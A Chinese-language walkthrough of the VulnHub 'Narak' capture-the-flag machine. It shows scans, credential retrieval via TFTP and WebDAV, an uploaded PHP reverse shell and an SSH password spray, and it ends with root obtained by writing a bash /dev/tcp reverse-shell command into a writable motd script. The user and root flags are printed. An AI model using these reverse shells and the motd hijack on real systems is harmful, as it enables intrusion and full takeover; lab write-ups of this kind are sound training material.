---
date: 2023-08-04T21:44:37+08:00
title : 'VulnHub-Narak'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.94 scan initiated Fri Aug  4 09:49:35 2023 as: nmap -sT -sC -sV -O -A -p22,80,3306,8080 -o nmap_details.txt 10.1.1.132
Nmap scan report for 10.1.1.132
Host is up (0.00051s latency).

PORT     STATE  SERVICE    VERSION
22/tcp   open   ssh        OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 71:bd:59:2d:22:1e:b3:6b:4f:06:bf:83:e1:cc:92:43 (RSA)
|   256 f8:ec:45:84:7f:29:33:b2:8d:fc:7d:07:28:93:31:b0 (ECDSA)
|_  256 d0:94:36:96:04:80:33:10:40:68:32:21:cb:ae:68:f9 (ED25519)
80/tcp   open   http       Apache httpd 2.4.29 ((Ubuntu))
|_http-title: HA: NARAK
|_http-server-header: Apache/2.4.29 (Ubuntu)
3306/tcp closed mysql
8080/tcp closed http-proxy
MAC Address: 00:0C:29:E4:68:C8 (VMware)
Aggressive OS guesses: Linux 3.2 - 4.9 (98%), Linux 3.10 - 4.11 (94%), Linux 3.12 (94%), Android 4.1.1 (92%), Android 4.2.2 (Linux 3.4) (92%), Linux 2.6.32 (92%), Netgear ReadyNAS 2100 (RAIDiator 4.2.24) (92%), Linux 3.18 (92%), Linux 2.6.32 - 3.10 (92%), Linux 3.16 (91%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

# Nmap 7.94 scan initiated Fri Aug  4 09:50:46 2023 as: nmap --script=vuln -p22,80 -o nmap_vuln.txt 10.1.1.132
Nmap scan report for 10.1.1.132
Host is up (0.00056s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
| http-internal-ip-disclosure:
|_  Internal IP Leaked: 127.0.1.1
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.1.1.132
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.1.1.132:80/
|     Form id:
|_    Form action: images/666.jpg
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum:
|   /images/: Potentially interesting directory w/ listing on 'apache/2.4.29 (ubuntu)'
|_  /webdav/: Potentially interesting folder (401 Unauthorized)

$ sudo nmap -sU --top-ports 20 192.168.150.133 -o nmap_udp.txt
Starting Nmap 7.94 ( https://nmap.org ) at 2023-08-04 10:01 EDT
Nmap scan report for 192.168.150.133
Host is up (0.00051s latency).

PORT      STATE         SERVICE
53/udp    open|filtered domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
123/udp   open|filtered ntp
135/udp   open|filtered msrpc
137/udp   open|filtered netbios-ns
138/udp   open|filtered netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   open|filtered snmp
162/udp   open|filtered snmptrap
445/udp   open|filtered microsoft-ds
500/udp   open|filtered isakmp
514/udp   open|filtered syslog
520/udp   open|filtered route
631/udp   open|filtered ipp
1434/udp  open|filtered ms-sql-m
1900/udp  open|filtered upnp
4500/udp  open|filtered nat-t-ike
49152/udp open|filtered unknown

$ gobuster dir -u http://10.1.1.132/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,zip
/.html                (Status: 403) [Size: 275]
/.php                 (Status: 403) [Size: 275]
/images               (Status: 301) [Size: 309] [--> http://10.1.1.132/images/]
/index.html           (Status: 200) [Size: 2998]
/tips.txt             (Status: 200) [Size: 58]
/webdav               (Status: 401) [Size: 457]
/.html                (Status: 403) [Size: 275]
/.php                 (Status: 403) [Size: 275]
/server-status        (Status: 403) [Size: 275]

$ cat tips.txt
Hint to open the door of narak can be found in creds.txt.
```

我们从直接访问creds.txt是无法浏览到这个文件的，所以此文件是不在网页上能够展示的。

```text
$ tftp 10.1.1.132
tftp> get abc
Transfer timed out.
```

tftp服务连接成功，但是无法通过报错获得目录信息

想到tips.txt中提示的creds.txt文件，尝试获得

```text
tftp> get creds.txt
```

无报错，成功获得

```text
$ cat creds.txt
eWFtZG9vdDpTd2FyZw==
```

base64解码一下

```text
$ cat creds.txt | base64 -d
yamdoot:Swarg
```

获得一组凭据，ssh尝试登录

登录失败

我们想到还有webdav也需要凭据

尝试登录

```text
http://10.1.1.132/webdav
```

成功登录！

但是里面没有信息

```text
$ davtest --url http://10.1.1.132/webdav --auth yamdoot:Swarg
********************************************************
 Testing DAV connection
OPEN            SUCCEED:                http://10.1.1.132/webdav
********************************************************
NOTE    Random string for this session: nERe_I
********************************************************
 Creating directory
MKCOL           SUCCEED:                Created http://10.1.1.132/webdav/DavTestDir_nERe_I
********************************************************
 Sending test files
PUT     jhtml   SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.jhtml
PUT     jsp     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.jsp
PUT     pl      SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.pl
PUT     txt     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.txt
PUT     aspx    SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.aspx
PUT     cgi     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.cgi
PUT     php     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.php
PUT     asp     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.asp
PUT     cfm     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.cfm
PUT     shtml   SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.shtml
PUT     html    SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.html
********************************************************
 Checking for test file execution
EXEC    jhtml   FAIL
EXEC    jsp     FAIL
EXEC    pl      FAIL
EXEC    txt     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.txt
EXEC    txt     FAIL
EXEC    aspx    FAIL
EXEC    cgi     FAIL
EXEC    php     SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.php
EXEC    php     FAIL
EXEC    asp     FAIL
EXEC    cfm     FAIL
EXEC    shtml   FAIL
EXEC    html    SUCCEED:        http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.html
EXEC    html    FAIL

********************************************************
/usr/bin/davtest Summary:
Created: http://10.1.1.132/webdav/DavTestDir_nERe_I
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.jhtml
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.jsp
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.pl
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.txt
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.aspx
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.cgi
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.php
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.asp
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.cfm
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.shtml
PUT File: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.html
Executes: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.txt
Executes: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.php
Executes: http://10.1.1.132/webdav/DavTestDir_nERe_I/davtest_nERe_I.html
```

发现可以执行php

上传反弹shell的php文件

```text
$ cadaver http://10.1.1.132/webdav
Authentication required for webdav on server `10.1.1.132':
Username: yamdoot
Password: Swarg
dav:/webdav/> put
creds.txt              nmap_udp.txt           php-reverse-shell.php  tips.txt
nmap_details.txt       nmap_vuln.txt          shell.php
dav:/webdav/> put php-reverse-shell.php
Uploading php-reverse-shell.php to `/webdav/php-reverse-shell.php':
Progress: [=============================>] 100.0% of 5492 bytes succeeded.
```

![截图 1](assets/001.png)

上传成功!

```text
$ nc -lvnp 8888
listening on [any] 8888 ...
connect to [10.1.1.129] from (UNKNOWN) [10.1.1.132] 59580
Linux ubuntu 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64 x86_64 x86_64 GNU/Linux
 15:20:26 up 35 min,  0 users,  load average: 0.10, 0.05, 0.22
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$
```

成功获得初始shell！

```text
$ find / -writable -type f 2>/dev/null
```

执行后发现有很多文件，我们重新构造命令

```text
$ find / -writable -type f -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null
/mnt/hell.sh
/etc/update-motd.d/91-release-upgrade
/etc/update-motd.d/00-header
/etc/update-motd.d/50-motd-news
/etc/update-motd.d/80-esm
/etc/update-motd.d/80-livepatch
/etc/update-motd.d/10-help-text
/etc/apache2/users.password
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.cfm
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.txt
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.php
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.shtml
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.cgi
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.aspx
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.pl
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.asp
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.html
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.jhtml
/var/www/webdav/DavTestDir_nERe_I/davtest_nERe_I.jsp
/var/www/webdav/php-reverse-shell.php
/var/www/html/index.html
/var/www/html/style.css
/var/www/html/images/9.jpg
/var/www/html/images/10.jpg
/var/www/html/images/7.jpg
/var/www/html/images/666.jpg
/var/www/html/images/13.jpg
/var/www/html/images/3.jpg
/var/www/html/images/19.jpg
/var/www/html/images/4.jpg
/var/www/html/images/14.jpg
/var/www/html/images/16.jpg
/var/www/html/images/5.jpg
/var/www/html/images/12.jpg
/var/www/html/images/18.jpg
/var/www/html/images/15.jpg
/var/www/html/images/8.jpg
/var/www/html/images/6.jpg
/var/www/html/images/1.jpg
/var/www/html/images/2.jpg
/var/www/html/images/11.jpg
/var/www/html/images/17.jpg
/var/www/html/font.css
/var/www/DavLock
```

这样就舒服很多了

```text
$ cat /mnt/hell.sh
#!/bin/bash

echo"Highway to Hell";
--[----->+<]>---.+++++.+.+++++++++++.--.+++[->+++<]>++.++++++.--[--->+<]>--.-----.++++.
```

发现是brainfuck的语言，复制下来保存到本地的hell.bf文件中

```text
$ beef hell.bf
chitragupt

$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:100:102:systemd Network Management,,,:/run/systemd/netif:/usr/sbin/nologin
systemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd/resolve:/usr/sbin/nologin
syslog:x:102:106::/home/syslog:/usr/sbin/nologin
messagebus:x:103:107::/nonexistent:/usr/sbin/nologin
_apt:x:104:65534::/nonexistent:/usr/sbin/nologin
uuidd:x:105:109::/run/uuidd:/usr/sbin/nologin
narak:x:1000:1000:narak,,,:/home/narak:/bin/bash
sshd:x:106:65534::/run/sshd:/usr/sbin/nologin
yamdoot:x:1001:1001:,,,:/home/yamdoot:/bin/bash
inferno:x:1002:1002:,,,:/home/inferno:/bin/bash
```

发现以下几个用户有bash环境

```text
root
yamdoot
inferno
narak
```

创建一个username字典，内容为上面的用户名

```text
$ hydra -L username -p 'chitragupt' 10.1.1.132 ssh -vV -f

[INFO] Testing if password authentication is supported by ssh://root@10.1.1.132:22
[INFO] Successful, password authentication is supported by ssh://10.1.1.132:22
[ATTEMPT] target 10.1.1.132 - login "root" - pass "chitragupt" - 1 of 4 [child 0] (0/0)
[ATTEMPT] target 10.1.1.132 - login "yamdoot" - pass "chitragupt" - 2 of 4 [child 1] (0/0)
[ATTEMPT] target 10.1.1.132 - login "inferno" - pass "chitragupt" - 3 of 4 [child 2] (0/0)
[ATTEMPT] target 10.1.1.132 - login "narak" - pass "chitragupt" - 4 of 4 [child 3] (0/0)
[22][ssh] host: 10.1.1.132   login: inferno   password: chitragupt
[STATUS] attack finished for 10.1.1.132 (valid pair found)

$ ssh inferno@10.1.1.132
Warning: Permanently added '10.1.1.132' (ED25519) to the list of known hosts.
inferno@10.1.1.132's password: chitragupt
Welcome to Ubuntu 18.04 LTS (GNU/Linux 4.15.0-20-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

inferno@ubuntu:~$
```

登陆成功！

```text
inferno@ubuntu:~$ cat user.txt
Flag: {5f95bf06ce19af69bfa5e53f797ce6e2}
```

我们之前看到我们对于/etc/update-motd.d/00-header有写权限

```text
inferno@ubuntu:~$ ls -liah /etc/update-motd.d/00-header
131545 -rwxrwxrwx 1 root root 1.2K Apr  9  2018 /etc/update-motd.d/00-header
```

motd是全局性的东西，登录时执行的

我们直接利用

```text
写入bash -c 'bash -i >& /dev/tcp/10.1.1.129/6666 0>&1'
```

架起监听

这里要注意，你的bash语句必须位于#!/bin/sh之下，否则不会当做bash语句执行

如果你的vi交互非常奇怪，可以直接写入#!/bin/bash 换行在写入就可以了

ssh再次登录inferno用户

```text
$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [10.1.1.129] from (UNKNOWN) [10.1.1.132] 51470
bash: cannot set terminal process group (1175): Inappropriate ioctl for device
bash: no job control in this shell
root@ubuntu:/# id
uid=0(root) gid=0(root) groups=0(root)

root@ubuntu:/root# cat root.txt
██████████████████████████████████████████████████████████████████████████████████████████
█░░░░░░██████████░░░░░░█░░░░░░░░░░░░░░█░░░░░░░░░░░░░░░░███░░░░░░░░░░░░░░█░░░░░░██░░░░░░░░█
█░░▄▀░░░░░░░░░░██░░▄▀░░█░░▄▀▄▀▄▀▄▀▄▀░░█░░▄▀▄▀▄▀▄▀▄▀▄▀░░███░░▄▀▄▀▄▀▄▀▄▀░░█░░▄▀░░██░░▄▀▄▀░░█
█░░▄▀▄▀▄▀▄▀▄▀░░██░░▄▀░░█░░▄▀░░░░░░▄▀░░█░░▄▀░░░░░░░░▄▀░░███░░▄▀░░░░░░▄▀░░█░░▄▀░░██░░▄▀░░░░█
█░░▄▀░░░░░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░█░░▄▀░░████░░▄▀░░███░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░███
█░░▄▀░░██░░▄▀░░██░░▄▀░░█░░▄▀░░░░░░▄▀░░█░░▄▀░░░░░░░░▄▀░░███░░▄▀░░░░░░▄▀░░█░░▄▀░░░░░░▄▀░░███
█░░▄▀░░██░░▄▀░░██░░▄▀░░█░░▄▀▄▀▄▀▄▀▄▀░░█░░▄▀▄▀▄▀▄▀▄▀▄▀░░███░░▄▀▄▀▄▀▄▀▄▀░░█░░▄▀▄▀▄▀▄▀▄▀░░███
█░░▄▀░░██░░▄▀░░██░░▄▀░░█░░▄▀░░░░░░▄▀░░█░░▄▀░░░░░░▄▀░░░░███░░▄▀░░░░░░▄▀░░█░░▄▀░░░░░░▄▀░░███
█░░▄▀░░██░░▄▀░░░░░░▄▀░░█░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░█████░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░███
█░░▄▀░░██░░▄▀▄▀▄▀▄▀▄▀░░█░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░░░░░█░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀░░░░█
█░░▄▀░░██░░░░░░░░░░▄▀░░█░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀▄▀▄▀░░█░░▄▀░░██░░▄▀░░█░░▄▀░░██░░▄▀▄▀░░█
█░░░░░░██████████░░░░░░█░░░░░░██░░░░░░█░░░░░░██░░░░░░░░░░█░░░░░░██░░░░░░█░░░░░░██░░░░░░░░█
██████████████████████████████████████████████████████████████████████████████████████████


Root Flag: {9440aee508b6215995219c58c8ba4b45}

!! Congrats you have finished this task !!

Contact us here:

Hacking Articles : https://twitter.com/hackinarticles

Jeenali Kothari  : https://www.linkedin.com/in/jeenali-kothari/

+-+-+-+-+-+ +-+-+-+-+-+-+-+
 |E|n|j|o|y| |H|A|C|K|I|N|G|
 +-+-+-+-+-+ +-+-+-+-+-+-+-+
__________________________________
```
